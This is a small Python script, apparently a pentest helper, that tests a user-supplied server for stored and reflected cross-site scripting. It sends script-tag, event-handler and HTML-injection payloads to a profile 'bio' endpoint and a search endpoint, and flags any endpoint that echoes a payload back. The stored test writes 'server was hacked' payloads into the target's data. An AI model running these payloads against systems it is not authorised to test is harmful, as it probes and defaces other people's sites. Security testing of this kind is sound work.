import requests

base_url = input("enter a url :: ")
base_token = input("enter a token :: ")

payloads = [
    {"payload": "<script>alert('server was hacked by xss by chokey')</script>", "type": "script-tag"},
    {"payload": "<img src=x onerror=\"alert('server was hacked by xss by choke')\">", "type": "event-handler"},  
    {"payload": "<h1>HACKED BY HTML INJECTION</h1>", "type": "html-injection"}
]

def test_stored(base_url, token, payloads):
    results = []
    headers = {
        "Authorization": f"Bearer {token}",
        "Content-Type": "application/json"
    }
    for p in payloads:
        res = requests.post(f"{base_url}/api/auth/bio", headers=headers, json={"bio": p["payload"]})
        is_vuln = p["payload"] in res.text
        results.append({"payload": p["payload"], "type": p["type"], "vulnerable": is_vuln})
    return results

def test_reflected(base_url, payloads):
    results = []
    for p in payloads:
        res = requests.get(f"{base_url}/api/auth/search", params={"q": p["payload"]})
        is_vuln = p["payload"] in res.text
        results.append({"payload": p["payload"], "type": p["type"], "vulnerable": is_vuln})
    return results

stored_results = test_stored(base_url, base_token, payloads)
reflected_results = test_reflected(base_url, payloads)



def print_summary(results, label):
    print(f"--- {label} ---")
    for r in results:
        status = "VULNERABLE" if r["vulnerable"] else "safe"
        print(f"[{status}] ({r['type']}): {r['payload']}")



print_summary(stored_results, "STORED")
print_summary(reflected_results, "REFLECTED")






